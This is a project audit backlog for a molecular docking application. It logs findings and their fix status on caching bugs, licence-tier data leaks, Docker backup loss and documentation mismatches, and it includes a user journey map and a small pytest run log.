# Arene Docking: Master Audit Backlog

## Status Legend (added during remediation pass)

Findings below are being triaged and fixed in batches. Each finding ID may carry a trailing status tag:

- `[FIXED vYYYY-MM-DD]` — verified fixed in code, with a note on how it was confirmed (line refs and/or test added/passing).
- `[ALREADY OK — verified <date>]` — re-checked against current code and the described bug does not reproduce (either it was already fixed before this pass, or the original finding no longer applies); no code change made.
- `[WONTFIX — <reason>]` — intentionally deferred or rejected, with rationale.
- No tag — not yet re-verified since the original audit pass. **Do not assume broken**; re-check against current code before treating as open (see Current status snapshot).

Untagged findings are NOT necessarily still bugs — they simply haven't been re-checked yet in this pass. Do not assume untagged == broken.

## Current status snapshot (updated 2026-07-13)

**Remediation log is current through Batch 26 (untagged re-verify + product/test closure) plus 2026-07-13 ship polish (React version, Streamlit rollback, GPU customer + CI, ELN React push).** Earlier Phase/Batch work (Section A, Tier 2 B1–B13, Batches 14–25.1) remains in this file as historical evidence.

| Bucket | Status |
|--------|--------|
| Phase findings **P1–P12** with `[FIXED]` / `[ALREADY OK]` / `[WONTFIX]` | Closed or verified as stated on the row |
| Phase findings **still untagged** in tables | **15 rows** (test/CI debt + deferred policy): P3-012 (pre-dock filter order), P3-018, P4-011, P5-014, P6-014, P7-019, P9-011, P12-005–008, P12-010–012, P12-015 — do **not** assume broken; re-check before fixing |
| Enterprise **E-001–E-046** and Science **S-001–S-005** | Treated as remediated (second-pass baseline); reopen only with regression evidence |
| Second-pass **N-001–N-019** | **All FIXED** (Batch 24, verified 2026-07-09) — see section below |
| Third-pass **NEW-001–NEW-011** + OPEN-P2-007 / OPEN-P5-008 / OPEN-P4-012 / OPEN-P10-06 | **All FIXED** (Batch 25 + 25.1, verified 2026-07-09) — see section below |
| Batch 26 untagged re-verify | **Done 2026-07-09** — ALREADY OK / WONTFIX / FIXED tags applied; see **Batch 26** section |
| **P12-001** | **`[FIXED v2026-07-09 — Batch 26]`** — Batch 23 (5) + Batch 25/25.1 (4) + prior UI helpers + Batch 26 (`results_table`, `receptor_input`, `complexity_panel`); remaining UI helper gaps closed |
| **P12-009** | **`[FIXED v2026-07-13]`** — `gpu-image-smoke` CI + `docker-compose.customer.gpu.yml` |
| **R-001** (found 2026-12-18, not from the audit) | **FIXED on `main`** (#29, `f094b1a`; #28's duplicate resolved into it at `905e371`) — tests called `subprocess.run(["bash", ...])`, which on Windows resolves to the WSL launcher in System32, not Git Bash, and could block forever. Cost four confirming full-suite runs. `shutil.which`-based guards did not catch it; `conftest.posix_shell()` resolves an absolute path instead. See **Found during remediation** at the end of this file |
| **R-002** (found 2026-12-20, not from the audit) | **Open, unowned** — on the shipped Docker deployment the API's own project backups land in the container's writable layer (`backups` is mounted in no compose file, so `backup_dir()` always picks `/app/backups` over the mounted `/app/data/backups`) and are destroyed every time the app is stopped (`start.bat:136-138` runs `docker compose down` on a keypress), while `GET /ui/backup-status` still reports them as the latest good backup. Verified up to Docker semantics; no container run. See **Found during remediation** at the end of this file |
| **R-003** (found 2026-12-29, not from the audit) | **Open, unowned** — `GET /stations/{station_id}/results/overview` carries no feature gate, and two reads inside it load the per-target screening CSV with a bare `pd.read_csv` and no tier filter. A station that once ran GNINA therefore serves its CNN affinities to an **Academic** install: once as a chart series labelled "CNN affinity (pK)", once pivoted into a column named `Best_Affinity_kcal_mol` — a predicted pK under a kcal/mol heading, which **mislabels on Pro too**. **Downgrade-path tier leak, not a professor-beta defect:** a fresh Academic install cannot write such a CSV. Established by running the shipped functions on both tiers; no end-to-end API or built-bundle run, no pytest leg, nothing in the container. See **Found during remediation** at the end of this file |
| **R-004** (found 2026-12-29, not from the audit) | **Open, unowned** — the export column list is gated on the licence and never on whether any row holds a value, so a Pro or Enterprise install exports `CNN_Score`, `GNINA_Ranking_Score_pK` and `CNN_Affinity_pK` as three permanently-empty columns on **every** Vina run. `export/limitations.py` already states the principle this breaks (for the consensus columns) and `export/medchem_pack.py` already implements the fix. Not an Academic defect: Academic drops all three columns. See **Found during remediation** at the end of this file |
| Customer **v1.0.1** image tars | **`[ALREADY OK — verified 2026-07-09]`** — release tars contain `app/.docking_pro_build_mode=customer` |
| Mac `.dmg` / code-signing | **Deferred** — Docker Desktop + browser/`start.sh` on Mac for now |

**How to use this file on the next audit:** prefer `[FIXED]`/`[ALREADY OK]` tags and Batches 24–26 over narrative “Top Must-Fix” lists (some summaries are stale). Untagged ≠ open bug.

**Next-pass prompt (remaining work / untagged re-verify / P12 tests):** [`docs/NEXT_PASS_PROMPT.md`](docs/NEXT_PASS_PROMPT.md)

**Full product audit prompt:** [`docs/AUDIT_PROMPT.md`](docs/AUDIT_PROMPT.md) — paste into a new agent chat; it encodes this snapshot and forbids re-litigating Batch 24–26 / E- / S- / tagged FIXED items without regression proof.

**Batch 25 fix prompts (by category):** [`docs/BATCH_25_FIX_PROMPTS.md`](docs/BATCH_25_FIX_PROMPTS.md)

**Batch 26 fix prompts (4 chats):** [`docs/BATCH_26_FIX_PROMPTS.md`](docs/BATCH_26_FIX_PROMPTS.md)


### Confirmed already-fixed (found during a spot-check before batch remediation)

- **P3-002** `[ALREADY OK — verified 2026-07-07]` — `pre_dock_skips: list[str] = []` is now initialized unconditionally at `orchestrator.py:360`, before the `if not skip_pre_dock_filter:` branch, and passed through at line 819. The `NameError`/`UnboundLocalError` described in the original finding does not reproduce.
- **P11-001** `[ALREADY OK — verified 2026-07-07]` — `load_station_meta`, `save_station_meta`, `load_station_config`, `save_station_config`, and `delete_station` in `workspace/manager.py` all now call `validate_station_id(station_id)` as their first line (lines 125, 135, 144, 155, 169, 178). Path-traversal via `station_id` does not reproduce in these entry points.

### Confirmed already-fixed (second sweep, 2026-07-07 — post-Batch-23 final gap check)

Cross-referenced every finding ID against "Section A", "Tier 2 (B1-B13)", and Batches 14-23 to find IDs never mentioned as fixed anywhere. Four came up with no record; direct code inspection found all four already fixed (evidently as a side effect of an unrelated batch, never ID-tagged):

- **P1-005** `[ALREADY OK — verified 2026-07-07]` — `virtual_screening_gnina`'s merge (`gnina_engine.py:358-397`) now catches specific exceptions only (`pd.errors.EmptyDataError`, `pd.errors.ParserError`, `OSError`) instead of a bare `except Exception`, logs a warning, and preserves the unreadable file as `.corrupt`; a `.bak` copy is also written before merge and a fingerprint-mismatch run warning is raised via `add_run_warning()`. Matches the Vina path's defensive merge exactly.
- **P1-006** `[ALREADY OK — verified 2026-07-07]` — Both `gnina_engine.py:386` and `covalent_engine.py:265` now filter `df_old` to drop ligand names present in `df_new` before concatenation (`df_old = df_old[~df_old["ligand_name"].isin(df_new["ligand_name"])]`), matching the Vina merge's de-dup behavior. Re-running on an already-docked ligand no longer produces duplicate rows.
- **P1-010** `[ALREADY OK — verified 2026-07-07]` — `parse_p2rank_output()` (`pocket_detection.py:196-260`) now derives the pocket box size from the actual spatial extent of the P2Rank-reported lining residues (via `receptor_pdb`/`_residue_coord_lookup`) when available, only falling back to the fixed `default_size=20.0` cube when residue coordinates can't be resolved.
- **P4-008** `[ALREADY OK — verified 2026-07-07]` — `api/server.py::_redact_screening_rows()` (line 229) strips any column containing `"cnn"` from `GET /jobs/{id}/results/screening` rows unless `Feature.GNINA` is enabled for the resolved tier, closing the unredacted-GET gap described in the finding.
- **P6-005 / P6-006** `[ALREADY OK — verified 2026-07-07]` — `run_comparison.py::_run_engine_signature`/`_render_engine_mismatch_banner` and `matrix_results.py::_render_engine_disclosure_if_mixed` now warn when compared/merged runs used different scoring engines or docking modes (landed under Batch 17's "Run Comparison / Matrix views" fix, not originally ID-tagged to P6-005/006).
- **P6-008** `[ALREADY OK — verified 2026-07-07]` — `result_previews.py` now threads `view_scope`/`selected_run_id` through `_scoped_screening_df()` before discovering preview figures, so a scoped "latest run" view no longer shows campaign-wide/stale-run figures.
- **P11-011** `[ALREADY OK — verified 2026-07-07]` — `run_lock.lock_path()` resolves via `rel("runs", ...)`, which is station-scoped (per the `P3-019` `ContextVar`-based active-station fix), and `acquire_lock(pid, station_id, run_id)` takes `station_id` explicitly. Locks for two different stations do not block each other; the "single global lock for the whole deployment" concern in the original finding does not reproduce.
- **P3-001** `[FIXED v2026-07-07 — re-verified Batch 20]` — `run_pipeline()` acquires/releases the exclusive lock at entry/exit (`orchestrator.py:280-295`); `acquire_lock()` uses atomic `os.link` publish with boot-token + pid-start-time validation (`run_lock.py:160-215,122-151`). Regression: `test_run_pipeline_refuses_when_live_lock_held_by_other_pid`, `test_run_pipeline_releases_lock_on_success_and_failure`.
- **P3-003** `[FIXED v2026-07-07 — re-verified Batch 20]` — `_sweep_startup_stale_runs()` at every `run_pipeline()` entry (`orchestrator.py:278,233-250`) plus `sweep_stale_in_progress_runs()` (`run_manager.py:218-274`) repair orphaned `in_progress` manifests (dead lock PID or stale `started_at`). Regression: `test_orphan_in_progress_manifest_swept_after_abrupt_exit`, `test_startup_sweeper_recovers_dead_lock_run`.
- **P3-006** `[FIXED v2026-07-07 — re-verified Batch 20]` — ligand SDF/PDBQT cache identity is tier-independent: per-ligand `.meta` files keyed by `docking_param_fingerprint()` (`orchestrator.py:481-525`), not the Pro-only ADMET CSV. Academic reruns reuse cached PDBQT when identity matches. Regression: `test_orchestrator_keeps_ligand_cache_without_admet_csv`, `test_academic_ligand_cache_invalidates_on_random_seed_change`.
- **P3-007** `[FIXED v2026-07-07 — re-verified Batch 20]` — lock payload stores `boot_token` (PID-1 start + kernel `boot_id`) and `pid_start_time`; `_is_lock_owner_alive()` rejects stale locks after container restart or PID reuse (`run_lock.py:84-151`). Regression: `test_acquire_lock_reclaims_lock_from_previous_container_boot`, `test_acquire_lock_reclaims_lock_after_pid_reuse`.
- **P3-009** `[FIXED v2026-07-07 — re-verified Batch 20]` — `create_run_folder()` uses atomic `mkdir(exist_ok=False)` with random-suffix retry on collision (`run_manager.py:42-74`). Regression: `test_create_run_folder_avoids_collision_on_same_timestamp`.
- **P3-019** `[FIXED v2026-07-07 — re-verified Batch 20]` — `paths.py` uses `ContextVar` (`_active_station_var`) and `active_station_context()` for per-task station scoping instead of a plain module global. Regression: `test_active_station_context_isolates_concurrent_threads`.
- **P3-010** `[FIXED v2026-07-07 — re-verified Batch 20]` — `_prepare_receptor_conformer` cache meta uses `file_content_fingerprint()` (SHA-256 of bytes + `mtime_ns`), not second-resolution `int(st_mtime)` (`orchestrator.py:141-142`, `cache_fingerprint.py:11-20`). Regression: `test_file_content_fingerprint_changes_when_bytes_change_same_mtime`, `test_prepare_receptor_conformer_invalidates_on_content_change_same_mtime`.
- **P2-001** `[FIXED v2026-07-07]` — `collapse_protonation_screening_results` sorts on `best_cnn_affinity` then `best_affinity` before `drop_duplicates` (`protonation.py:212-219`); raises if neither column exists. Confirmed by `test_collapse_protonation_prefers_best_cnn_affinity`, `test_collapse_protonation_cnn_only_sorts_before_dedup`.
- **P2-002** `[FIXED v2026-07-07]` — `collapse_tautomer_screening_results` mirrors protonation: prefers `best_cnn_affinity` when present (`tautomer_tools.py:99-105`). Confirmed by `test_collapse_tautomer_prefers_best_cnn_affinity`, `test_collapse_tautomer_cnn_only_sorts_before_dedup`.
- **P2-003** `[FIXED v2026-07-07]` — `expand_ligands_with_tautomers` emits `_emit_run_warning()` on `ValueError` (`tautomer_tools.py:58-62`), matching protonation. Confirmed by `test_expand_ligands_with_tautomers_warns_on_value_error`.
- **P2-004** `[FIXED v2026-07-07]` — `_first_defined_isomer` raises when multiple undefined stereoisomers exist (`enantiomer_tools.py:114-117`); single- or multi-center undefined inputs must use `enumerate_undefined_stereoisomers()`. Confirmed by `test_generate_rs_pair_rejects_undefined_multicenter_stereo`, `test_generate_rs_pair_rejects_single_undefined_center`.
- **P3-004** `[FIXED v2026-07-07]` — `_token_match_keys()` expands `A:217` to bare resnum `217` for intersection with PLIP `ASP217` cells (`pharmacophore_filter.py:46-72`). Confirmed by `test_row_passes_hbond_filter`, `test_filter_screening_by_required_hbonds_chain_resnum_token`.
- **P10-01** `[FIXED v2026-07-07 — re-verified Phase 10]` — `CUSTOMER_INSTALL.md` Step 2 unconditionally documents `docker load -i docking-pro-image.tar`; `start.sh` and `start.bat` detect customer compose + missing local image and print `docker load` guidance instead of a misleading build fallback. Regression: `test_customer_install_step2_requires_docker_load`, `test_start_sh_customer_missing_image_instructs_docker_load`, `test_start_bat_customer_missing_image_instructs_docker_load`.
- **P10-02** `[FIXED v2026-07-07 — re-verified Phase 10]` — `resolve_compose_file()` validates file existence on every branch; `env_prebuilt_enabled()` accepts quoted/cased/whitespace `.env` variants via `_env_get()`. Customer-only folders without `docker-compose.yml` raise actionable `ComposeResolveError`. `start.bat` no longer silently falls back to `docker-compose.yml` when the resolver fails. Regression: `test_resolve_prebuilt_env_variations`, `test_resolve_customer_only_folder_without_env_errors`, `test_resolve_missing_default_compose_errors`, `test_start_bat_routes_compose_through_resolver`.
- **P10-03** `[FIXED v2026-07-07 — re-verified Phase 10]` — `MPLCONFIGDIR=/tmp/matplotlib` is on `docking-pro` (main UI) in `docker-compose.customer.yml`, matching dev/gpu; not set on `docking-pro-api`. Regression: `test_customer_compose_ui_service_parity_with_dev`.
- **P10-04** `[FIXED v2026-07-07 — re-verified Phase 10]` — `start.bat` parses `--gpu`, routes compose selection through `resolve-compose-file.py --gpu` (no `findstr` shortcut); `CUSTOMER_INSTALL.md` documents `start.bat --gpu` for Windows. Regression: `test_start_bat_routes_compose_through_resolver`, `test_customer_install_documents_windows_gpu`, `test_resolve_gpu_with_prebuilt_env`, `test_resolve_gpu_via_docking_pro_gpu_env`.
- **P10-05** `[FIXED v2026-07-07 — re-verified Phase 10]` — `docking-pro` in `docker-compose.customer.yml` has the same Streamlit `healthcheck:` block as dev/gpu. Regression: `test_customer_compose_ui_service_parity_with_dev`.

## Phase Log

# Phase 0 — Repo & Journey Map (read-only)

## 1. Repo enumeration (top-level + `src/docking_pro/*`)

**Top level:** `.github/`, `bin/`, `config/`, `data/`, `desktop/`, `docs/`, `legacy/`, `results/`, `runs/`, `scripts/`, `src/`, `tests/`, `workspaces/`, plus `Dockerfile`, `Dockerfile.gpu`, `docker-compose{,.customer,.gpu}.yml`, `pyproject.toml`, `requirements*.txt`, `start*.sh/.bat/.vbs`, `run_local.sh`, `refresh.sh`, `open.sh`, `CUSTOMER_INSTALL.md`, `README.md`, `VERSION`.

**`src/docking_pro/` subpackages:** `api/` (server.py, job_store.py), `batch/` (queue_runner.py), `chemistry/` (vs_metrics, tautomer_tools, reference_ligands, sascorer, ensemble_tools, enantiomer_tools, warhead_presets, protonation, sa_score/), `cloud/` (job_submitter, aws_batch), `compliance/` (audit_trail), `db/` (workspace_db), `export/` (methods_export, report_export, pdf_export), `licensing/` (tier, tier_manager, license_manager), `pipeline/` (orchestrator, docking_engine, gnina_engine, covalent_engine/covalent_prep, grid_box, pocket_detection, protein_prep, ligand_prep, analysis, dry_run, run_lock, cancel, config_utils, run_defaults, pipeline_utils, receptor_paths, plip_backfill), `ui/` (app.py + `components/` — 20 files), `validation/` (smiles_validator, pdb_validator, receptor_validation), `viz/` (publication_plots, chimerax_export), `workflow/` (station_io, run_manager, cache_manager, results_policy/results_view, pharmacophore_filter, pre_dock_filter, complexity_estimate, ensemble_io, duplicate_ligands), `workspace/` (manager, demo_loader). No dedicated `cli/` package exists — CLI is exposed via `python -m` entry points inside `pipeline`, `batch`, `validation`.

`legacy/` (incl. `legacy/warfarin_hub/`) is explicitly marked in its own README as a **read-only archive**, "not used by the production Arene Docking application." It isn't part of the caller's ownership list at all — see gap note below.

---

## 2. Doc vs Reality

| Doc Claim | File/Path Checked | Matches? | Note |
|---|---|---|---|
| `docker compose run --rm docking-pro python -m docking_pro.pipeline.orchestrator "$@"` (CLI_QUICKSTART.md) | `src/docking_pro/pipeline/orchestrator.py:177-185,793` | ✅ | `argparse` with `--config/--dry-run/--plip/--force-reprotonation/--flexible/--no-flexible/--report-all`, `if __name__ == "__main__": main()` |
| `python -m docking_pro.batch.queue_runner --ligands-csv ... --receptor-name TARGET` | `src/docking_pro/batch/queue_runner.py:272-278,338` | ✅ | Also supports `--config`, `--s3-input-prefix`, `--no-plip`; `--receptor-name` is `required=True` |
| `python -m docking_pro.validation.receptor_validation --config workspaces/my_station/config.yaml` | `src/docking_pro/validation/receptor_validation.py:609-614` | ❌ | `--target` is **required** and is not shown in the doc's example; running the doc's literal command errors out with "the following arguments are required: --target" |
| Prebuilt vs dev compose file selection via `DOCKING_PRO_USE_PREBUILT` | `scripts/lib/compose-file.sh` (referenced by `start.sh`), `.env.example:17-23` | ✅ | Confirmed via `start.sh:111` (`compose_file_resolve`) |
| `./start.sh --gpu` starts GNINA CUDA image | `start.sh:99-103,193-195`, `docker-compose.gpu.yml` | ✅ | Sets `DOCKING_PRO_GPU=1`, resolves to `docker-compose.gpu.yml`, `GNINA_GPU=1` env |
| Outputs under `workspaces/{station}/results/`, `runs/`, `logs/docking_pro.log` | `src/docking_pro/paths.py:85-104` | ✅ | `setup_runtime_directories()` creates exactly these trees |
| REST API on port 8000, `docking-pro-api` service | `docker-compose.yml:34-65`, `docker-compose.customer.yml:22-56` | ✅ | Both compose files define it, `command: python -m docking_pro.api.server` |
| API auto-starts when stack runs (`./start.sh` then curl :8000) | `start.sh:186-190` vs `docker-compose.yml` | ⚠️ Partial | `docking-pro-api` is behind `profiles: ["api"]`; `start.sh` only adds `--profile api` when tier is pro/enterprise/biotech/premium. Under the **customer default `DOCKING_PRO_TIER=academic`**, the container never starts — a plain `curl localhost:8000/health` gets connection-refused, not a JSON 403 |
| "REST API returns 403 unless tier is pro/enterprise" (API_QUICKSTART.md) | `src/docking_pro/api/server.py:540-541,551-552` | ✅ (code-level) / ❌ (reachability) | The 403 logic (`Feature.REST_API` check) is real, but per the row above the container that would emit it isn't running in the exact scenario the doc describes |
| `DOCKING_PRO_TIER=academic\|pro\|biotech\|premium\|enterprise` | `start.sh:75`, `.env.example:3` vs `src/docking_pro/licensing/tier_manager.py:10-13,106` | ⚠️ Partial | `ProductTier` enum only has `ACADEMIC/PRO/ENTERPRISE`. `biotech`/`premium` are accepted as **string aliases** that resolve to `PRO` (`PRO_ALIASES`), not first-class tiers — doc/script wording ("Product tier: academic, pro, biotech, premium, or enterprise") is misleading since there are really only 3 tiers |
| `/jobs/dry-run`, `/jobs`, `/jobs/{id}`, `/jobs/{id}/results`, `/jobs/{id}/events` (SSE), `/jobs/{id}/results/screening` | `src/docking_pro/api/server.py:494-664` | ✅ | All routes exist with matching status codes (400/401/403/404/409/503) and field names (`queue_position`, `run_id`, `pipeline_status`) |
| Queued/running jobs persisted to `workspaces/.api_jobs.json` | `src/docking_pro/api/job_store.py:13-19` | ✅ | Exact path; also physically present on disk in `workspaces/.api_jobs.json` |
| Desktop app: Tauri WebView, quit dialog "Stop services"/"Leave running" | `desktop/src-tauri/src/lib.rs:271-284,430-438` | ✅ | Exact button labels and `docker compose down` call match DUAL_TRACK.md/CUSTOMER_INSTALL.md |
| Desktop opens `http://127.0.0.1:8000/app` (React default; Streamlit `:8501` via `--profile streamlit`) | `docker-compose.yml` API service + `DOCKING_PRO_UI` | ✅ | |
| `bin/Arene Docking.exe`, fallback to `start-desktop-dev.vbs` (DEV_DESKTOP.md) | `bin/` listing | ✅ | Both files present |
| `scripts/sync-desktop.sh`, `scripts/link-desktop-to-wsl.ps1`, `scripts/build-desktop-windows.ps1`, `scripts/resolve-compose-file.py`, `scripts/update-customer.sh` | `scripts/` listing | ✅ | All present |
| "Salt/counter-ion SMILES reduced to largest organic fragment", "Protonation at pH 7.4 via Dimorphite-DL" (SCIENTIFIC_LIMITATIONS.md) | `src/docking_pro/chemistry/protonation.py` (not fully read this phase — flagged for Phase on Chemistry) | ⏭ Deferred | Plausible given file exists; full behavioral verification belongs to the Chemistry audit phase, not Phase 0 |
| "Covalent warhead–residue pairing is CYS-only in v1" | `src/docking_pro/pipeline/covalent_engine.py`, `chemistry/warhead_presets.py` (not read in depth this phase) | ⏭ Deferred | File names support the claim; deep verification deferred to Science-engine phase |
| `scripts/generate-customer-license.sh pro`, `scripts/update-customer.sh`, `scripts/verify_desktop_launch.sh` (UPDATES.md) | `scripts/` listing | ✅ | All present |
| `docker exec docking-pro python -m pytest tests/ -q` (UPDATES.md release checklist) | `.github/workflows/ci.yml:24-31` | ⚠️ Minor mismatch | CI actually uses `docker compose run --rm --no-deps ... python -m pytest tests/ -q --tb=line -p no:cacheprovider` against a fresh container, not `docker exec` into an already-running one. Both work, but the doc's exact command assumes a container from `docker compose up -d` is already up, which isn't stated |
| CI test matrix: academic/pro/enterprise | `.github/workflows/ci.yml:16` | ✅ | Matches the real 3-value `ProductTier` enum (not the 5-value list in `.env.example`/`start.sh`) |
| `legacy/warfarin_hub/README.md`: "not used by production app" | `legacy/warfarin_hub/README.md:4` | ✅ | Self-consistent, and no `src/docking_pro/` import references `legacy/` |
| `pyproject.toml` package name/version `docking-pro` 1.0.0, packages from `src/` | `pyproject.toml` | ✅ | Matches `VERSION` file convention referenced across docs |

---

## 3. User Journey Map

1. **Install** — `CUSTOMER_INSTALL.md` Step 1 (Docker install) → `scripts/install-docker-wsl.sh` (WSL only).
2. **Start the stack** — `./start.sh` / `start.bat` (browser mode) or `./start-desktop.sh` / `start-desktop.bat` / `bin/Arene Docking.exe` (desktop mode) → resolves compose file via `scripts/lib/compose-file.sh` → `docker-compose.yml` (dev) or `docker-compose.customer.yml` (prebuilt) → API health-checked on `:8000` (React at `/app`); optional Streamlit rollback on `:8501` when `DOCKING_PRO_UI=streamlit`.
3. **Station (workspace) selection/creation** — sidebar UI: `src/docking_pro/ui/components/station_selector.py` (`render_station_selector`, `render_station_setup_main`) → backed by `src/docking_pro/workspace/manager.py` (`create_station`, `list_stations`, `station_root` via `src/docking_pro/paths.py`).
4. **Targets/receptors ("1. Setup" tab)** — `src/docking_pro/ui/app.py:1600-1620` → `ui/components/receptor_input.py`, `ui/components/library_tables.py` (`render_receptor_library_editor`, `render_quick_add_target`) → `pipeline/config_utils.py`, `pipeline/receptor_paths.py`, `validation/receptor_validation.py`.
5. **Ligands ("2. Ligands" tab)** — `ui/components/ligand_input.py` (single SMILES / CSV / structure batch upload), `chemistry/enantiomer_tools.py`, `chemistry/tautomer_tools.py`, dedup via `workflow/duplicate_ligands.py`.
6. **Dry-run validation ("3. Run" tab)** — `ui/app.py:1795-1932` button "Dry-run validation" → `pipeline/dry_run.py::validate_pipeline_config`. Equivalent CLI: `orchestrator.py --dry-run`. Equivalent API: `POST /jobs/dry-run` in `api/server.py:533-542`.
7. **Dock** — UI "Start Docking" button (`ui/app.py:1942-1962`) spawns a subprocess running `pipeline/orchestrator.py::run_pipeline`, which drives `pipeline/docking_engine.py` (Vina) / `pipeline/gnina_engine.py` (GNINA), `pipeline/covalent_engine.py`, `pipeline/pocket_detection.py`, `pipeline/grid_box.py`; batch alt path via `ui/components/batch_run.py` → `batch/queue_runner.py`; cloud alt path via `cloud/job_submitter.py` / `cloud/aws_batch.py`.
8. **Results ("4. Results" tab)** — `ui/app.py:1972-2015` (`overview_tab, hits_tab, interactions_tab, structures_tab, compare_tab`) → `ui/components/results_table.py`, `results_filters.py`, `plip_panel.py`, `vs_metrics_panel.py`, `structure_viewer.py`, `run_comparison.py`; backed by `workflow/results_view.py`, `workflow/results_policy.py`, `workflow/run_manager.py`.
9. **Export ("5. Export" tab)** — `ui/components/export_panel.py` → `export/report_export.py`, `export/pdf_export.py`, `export/methods_export.py`; visualization export via `viz/chimerax_export.py`, `viz/publication_plots.py`.
10. **API job (automation path, parallel to 6-9)** — `POST /jobs` → `api/server.py:544-579` (validates via step 6 code path, runs step 7 pipeline synchronously in a worker thread) → poll `GET /jobs/{id}` or SSE `GET /jobs/{id}/events` → `GET /jobs/{id}/results` or `/results/screening`; job state persisted in `api/job_store.py` → `workspaces/.api_jobs.json`.
11. **Desktop quit** — `desktop/src-tauri/src/lib.rs:430-438` dialog "Stop services" (`docker compose down`, `lib.rs:271-284`) vs "Leave running".

---

## 4. Phase Ownership Map (confirmed with one correction/gap)

Your ownership list is confirmed as-is for: Science engine (`pipeline/`), Chemistry (`chemistry/`), Orchestration/caching (`workflow/`), Licensing (`licensing/`), UI (`ui/`), Export/viz (`export/`, `viz/`), API/batch/cloud (`api/`, `batch/`, `cloud/`), Desktop (`desktop/`), Deployment (`Dockerfile*`, `docker-compose*.yml`, `start.sh/bat`, `scripts/`), and Security/compliance/workspace (`compliance/`, `workspace/`, `db/`). One addition is needed: `src/docking_pro/validation/` (receptor/PDB/SMILES validators) isn't named in your list — it's tightly coupled to both the Science-engine phase (receptor prep correctness) and the dry-run/orchestration phase, so it should be explicitly assigned (recommend: Science engine phase, since `receptor_validation.py` is invoked as a pipeline pre-check and via its own CLI entry point). Also flag `legacy/` (including `legacy/warfarin_hub/`) as **out of scope for all 14 phases** per its own README ("not used by the production Arene Docking application") — worth a one-line disclaimer in whichever phase covers tests/tech debt so it isn't accidentally audited as if it were live code, and `config/default.yaml` plus root `data/`, `results/`, `runs/`, `workspaces/` (runtime/data volumes, not code) should be explicitly called out as non-code artifacts owned by the Deployment phase only for their volume-mount definitions, not their contents.

---

## 5. Stale/Broken Doc References

- **[Medium]** `docs/CLI_QUICKSTART.md`'s `receptor_validation` example omits the required `--target` flag; the command as written fails immediately (`argparse` error).
- **[Medium]** `docs/API_QUICKSTART.md` implies the REST API is always reachable at `:8000` after `./start.sh` and merely gated by a 403 for non-Pro tiers. In reality, `docking-pro-api` is a Compose `profiles: ["api"]` service that `start.sh` only activates for pro/enterprise/biotech/premium tiers — under the customer-default academic tier, the port isn't listening at all (connection refused), not a 403 JSON response.
- **[Low]** `.env.example` and `start.sh` advertise 5 tier values (`academic|pro|biotech|premium|enterprise`), but `licensing/tier_manager.py`'s `ProductTier` enum only has 3 real tiers (`ACADEMIC/PRO/ENTERPRISE`); `biotech`/`premium` are just string aliases collapsing to `PRO`. Not incorrect, but likely to confuse anyone reading `.env.example` literally as 5 distinct product tiers.
- **[Low]** `docs/UPDATES.md` release checklist's `docker exec docking-pro python -m pytest tests/ -q` differs from the actual CI invocation (`docker compose run --rm --no-deps ... pytest tests/ -q --tb=line -p no:cacheprovider` in `.github/workflows/ci.yml`) — functionally similar but assumes a state (container already up via `docker compose up -d`) not mentioned in the same step.
- **[Low]** No `src/docking_pro/validation/` package is called out in any of the three "dual track" docs even though it's a user-facing CLI entry point (`python -m docking_pro.validation.receptor_validation`) — easy to miss during a later audit pass if not explicitly assigned to a phase.

All files read; supporting pytest run completed (15/15 passed). Below is the Phase 1 audit output.

## Docker test run

```
docker exec docking-pro python -m pytest tests/test_docking_engine.py tests/test_gnina_engine.py \
  tests/test_covalent_engine.py tests/test_grid_box.py tests/test_pocket_detection.py -q --tb=line -p no:cacheprovider

...............                                                          [100%]
15 passed in 0.84s
```

**Result: 15/15 PASS.** (Note: this command only covers 5 of the 10 test files in scope — `test_docking_engine_schema.py`, `test_gnina_routing.py`, `test_covalent_prep.py`, `test_covalent_routing.py`, `test_flexible_receptor_fail_closed.py` were not run per your command, but I reviewed them statically below.)

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P1-001 [FIXED v2026-07-07 — Tier 2 B2] | High | Both | Bad science / caching | **Confirmed bug.** `_flex_cache_key` derives its cache key from `int(pdb_path.stat().st_mtime)` (second-resolution) plus the flex-residue list, not file content. If a receptor PDB is regenerated (e.g. re-protonated) within the same wall-clock second and reuses the same filename stem, `prepare_flexible_receptor` finds the old `_rigid.pdbqt`/`_flex.pdbqt` files still on disk and silently reuses the stale flexible-receptor split against new coordinates. | Include a content hash (e.g. sha256 of file bytes) in the cache key instead of/alongside truncated mtime. | `src/docking_pro/pipeline/docking_engine.py:182-186`, `:233-238` | Yes |
| P1-002 [FIXED v2026-07-07 — Tier 2 B2] | High | Both | Bad science / caching | **Confirmed bug.** `prepare_covalent_ligand_for_target`'s cache key hashes `receptor_pdb` as a path string only — no mtime or content hash at all. If the receptor PDB at that path is overwritten (e.g. re-run of receptor prep) the cached covalent conjugate PDBQT (built with `--receptor <old file>`) is reused unchanged, silently docking against stale receptor geometry. | Add a content hash or mtime of `receptor_pdb` to `cache_key`. | `src/docking_pro/pipeline/covalent_prep.py:156-163` | Yes |
| P1-003 [FIXED v2026-07-07 — Tier 2 B2] | Medium | Vendor | Bad science / command construction | **Confirmed bug.** `compute_vina_maps(..., force_even_voxels=True)` is only used in the multi-ligand batch fast path; the single-ligand path (`_run_vina_docking_impl`) and covalent docking (`run_covalent_vina_docking`) omit `force_even_voxels`. Identical box parameters can therefore produce a differently-discretized grid — and potentially different scores — purely depending on whether a ligand is docked alone or as part of a ≥2-ligand batch. This directly contradicts the "command construction should match documented defaults" expectation and undermines the reproducibility guarantee in `docs/SCIENTIFIC_LIMITATIONS.md:30-32`. | Use `force_even_voxels=True` consistently in all three `compute_vina_maps` call sites. | `src/docking_pro/pipeline/docking_engine.py:315-318` (missing), `:644` (has it); `src/docking_pro/pipeline/covalent_engine.py:59-62` (missing) | Yes |
| P1-004 [FIXED v2026-07-07 — Section A Batch 8] | High | Both | Bad science / receptor resolution | **Confirmed bug.** Two different "find the protonated receptor for a target" helpers use opposite tie-breaks when multiple protonated PDB variants exist: `find_protonated_receptor` returns `matches[-1]` (last sorted), while `resolve_protonated_receptor_pdb`'s fallback branch returns `matches[0]` (first sorted). If different call sites in the app use these two functions (the latter's own docstring says "for PLIP and visualization"), the receptor structure used for docking could differ from the one used for interaction/visualization of the *same run*, with no error raised. | Deduplicate into a single resolver with one documented tie-break rule (prefer explicit run manifest path over glob heuristics). | `src/docking_pro/pipeline/protein_prep.py:219-230` vs `src/docking_pro/pipeline/receptor_paths.py:47-51` | Yes |
